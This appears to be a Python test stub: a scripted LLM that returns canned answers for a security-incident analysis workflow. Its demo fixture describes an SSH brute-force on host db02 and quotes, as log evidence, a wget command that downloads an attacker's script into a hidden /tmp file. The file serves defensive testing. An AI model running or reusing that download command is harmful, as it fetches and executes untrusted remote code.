# подставная модель для тестов и офлайн-демо: отвечает заранее заданными ответами
import json
import threading

from .llm import LLMError, Reply, SchemaNotSupported

# ключи для workflow: по ним шаг узнается по системному промпту
STEP_KEYS = {
    "step1": "Определи тип инцидента",
    "step2a": "Извлеки индикаторы",
    "step2b": "Оцени критичность",
    "step3": "Предыдущие шаги",
}


class ScriptedLLM:
    def __init__(self, answers, mode="json_schema", supports_schema=True):
        if isinstance(answers, dict):
            self.answers = {STEP_KEYS.get(k, k): list(v) for k, v in answers.items()}
        else:
            self.answers = {"": list(answers)}
        self.mode = mode
        self.model = "scripted"
        self.schema_supported = None
        self.supports_schema = supports_schema
        self.requests = []
        self.lock = threading.Lock()

    def _queue(self, messages):
        system = messages[0]["content"]
        for key, queue in self.answers.items():
            if key in system:
                return queue
        raise LLMError("ScriptedLLM: нет ответов для этого промпта")

    def complete(self, messages, response_format=None):
        if response_format and response_format.get("type") == "json_schema" and not self.supports_schema:
            raise SchemaNotSupported("No endpoints found that can handle the requested parameters")
        with self.lock:
            self.requests.append({"messages": [dict(m) for m in messages], "response_format": response_format})
            queue = self._queue(messages)
            if not queue:
                raise LLMError("ScriptedLLM: ответы закончились")
            answer = queue.pop(0)
        if isinstance(answer, Exception):
            raise answer
        if isinstance(answer, dict):
            answer = json.dumps(answer, ensure_ascii=False)
        prompt_tokens = sum(len(m["content"]) for m in messages) // 4  # грубая оценка
        return Reply(text=answer, prompt_tokens=prompt_tokens, completion_tokens=len(answer) // 4, seconds=0.0)

    def ask_json(self, system, user, schema, usage, context=None, format_in_prompt=True):
        from .structured import StructuredOutputError, generate

        result = generate(self, system, user, schema, usage, mode=self.mode, context=context,
                          format_in_prompt=format_in_prompt, allow_wrapped=True)
        if not result.ok:
            raise StructuredOutputError(result)
        return result.value


DEMO_CASE = "ssh_bruteforce_success"
DEMO_ANSWERS = {
    "step1": {
        "incident_type": "brute_force", "secondary_type": "malware", "confidence": 0.9, "attack_succeeded": True,
        "affected_hosts": ["db02"],
        "evidence": ["Accepted password for deploy from 198.51.100.77 port 40188 ssh2",
                     "COMMAND=/usr/bin/wget -q http://198.51.100.77:8080/x.sh -O /tmp/.x.sh"],
        "reasoning": "После серии неудачных попыток выполнен вход под deploy, затем через sudo скачан и запущен скрипт.",
    },
    "step2a": {"ips": ["198.51.100.77"], "domains": [], "urls": ["http://198.51.100.77:8080/x.sh"], "hashes": []},
    "step2b": {"severity": "critical", "mitre_techniques": ["T1110", "T1078", "T1053.003"],
               "reasoning": "Успешный вход и выполнение команд от root, изменен crontab."},
    "step3": {"summary": "Пароль deploy на db02 подобран с 198.51.100.77, затем от root загружен и запущен скрипт.",
              "recommended_actions": ["Изолировать db02", "Заблокировать 198.51.100.77", "Сменить пароль deploy"]},
}